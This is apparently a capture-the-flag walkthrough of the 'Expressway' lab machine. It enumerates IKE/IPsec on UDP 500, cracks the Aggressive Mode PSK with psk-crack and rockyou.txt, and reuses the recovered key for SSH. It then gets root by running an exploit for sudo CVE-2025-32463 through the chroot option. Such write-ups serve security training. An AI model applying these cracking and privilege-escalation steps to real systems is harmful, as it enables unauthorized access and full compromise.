### 1. Nmap scan

We start with an Nmap scan to identify the open TCP ports on the target machine.

```bash
nmap -p22 -Pn -sSVC -n --min-rate 5000 10.10.11.87 -vvv
```

Output:

```bash
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 10.0p2 Debian 8 (protocol 2.0)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

As we can see, only port **22/tcp (SSH)** is open. Therefore, we need to obtain a user and its credentials to access the system.

### 2. UDP port scan

Since the previous scan only found one open TCP port, we proceed to scan UDP ports, as there may be additional services reachable over this protocol.

```bash
nmap -sU -sS -sV -vvv --top-ports 200 -T4 10.10.11.87
```

Output:

```bash
PORT      STATE         SERVICE       REASON              VERSION
22/tcp    open          ssh           syn-ack ttl 63      OpenSSH 10.0p2 Debian 8 (protocol 2.0)
68/udp    open|filtered dhcpc         no-response
69/udp    open|filtered tftp          no-response
136/udp   open|filtered profile       no-response
500/udp   open          isakmp?       udp-response ttl 63
517/udp   open|filtered talk          no-response
631/udp   open|filtered ipp           no-response
3052/udp  open|filtered apc-3052      no-response
3456/udp  open|filtered IISrpc-or-vat no-response
4500/udp  open|filtered nat-t-ike     no-response
5001/udp  open|filtered commplex-link no-response
11487/udp open|filtered unknown       no-response
49185/udp open|filtered unknown       no-response
49191/udp open|filtered unknown       no-response
49192/udp open|filtered unknown       no-response
```

Although there are several filtered ports, the one that stands out the most is **port 500/udp**, which corresponds to the **ISAKMP** service.

### 3. ISAKMP enumeration

ISAKMP is used to establish VPN tunnels via IPsec.

To enumerate it we use the **ike-scan** tool and check whether it is configured with **PSK** and **Aggressive Mode**.

```bash
ike-scan -M -A 10.10.11.87
```

Output:

```bash
Starting ike-scan 1.9.5 with 1 hosts (http://www.nta-monitor.com/tools/ike-scan/)
10.10.11.87	Aggressive Mode Handshake returned
	HDR=(CKY-R=4667af23f57e7077)
	SA=(Enc=3DES Hash=SHA1 Group=2:modp1024 Auth=PSK LifeType=Seconds LifeDuration=28800)
	KeyExchange(128 bytes)
	Nonce(32 bytes)
	ID(Type=ID_USER_FQDN, Value=ike@expressway.htb)
	VID=09002689dfd6b712 (XAUTH)
	VID=afcad71368a1f1c96b8696fc77570100 (Dead Peer Detection v1.0)
	Hash(20 bytes)
```

The output confirms the following:

- Aggressive Mode enabled
- Authentication via PSK
- User identity: `ike@expressway.htb`
- XAUTH support

### 4. Exploitation

We save the handshake to a file compatible with **psk-crack**.

```bash
ike-scan -M -A --id=ike@expressway.htb --pskcrack=ike.psk 10.10.11.87
```

Next we crack the PSK using **rockyou.txt**.

```bash
psk-crack -d /usr/share/wordlists/rockyou.txt ike.psk
```

Output:

```bash
key "freakingrockstarontheroad" matches SHA1 hash e17576845bb0dd9d63074b6fb21f4c4de1cf84b9
```

The PSK is successfully recovered.

### 5. SSH access

We try credential reuse and manage to log in over SSH with the user **ike**.

```bash
ssh ike@10.10.11.87
```

Once inside, we obtain the user flag.

### 6. Post-exploitation

In the user's home directory we find several tools related to privilege escalation.

```bash
ike@expressway:~$ ls
exploit.sh  linenum.sh  linpeas.sh  linpeas.sh.1  rev.elf  user.txt
```

This suggests that **exploit.sh** is probably the intended method for escalating privileges.

### 7. Privilege escalation

Reviewing the contents of the script, we see that it exploits the **CVE-2025-32463** vulnerability, which affects vulnerable versions of **sudo**.

The system uses the version:

```
ike@expressway:~$ sudo --version | head -n 1
Sudo version 1.9.17
```

The vulnerability allows abusing sudo's `--chroot (-R)` option to load attacker-controlled NSS libraries and obtain a shell as root.

### 8. Root access

We run the exploit:

```bash
./exploit.sh
```

Result:

```bash
[*] Running exploit…
root@expressway:/#
```

With this we gain access as **root**, completing the Expressway machine.
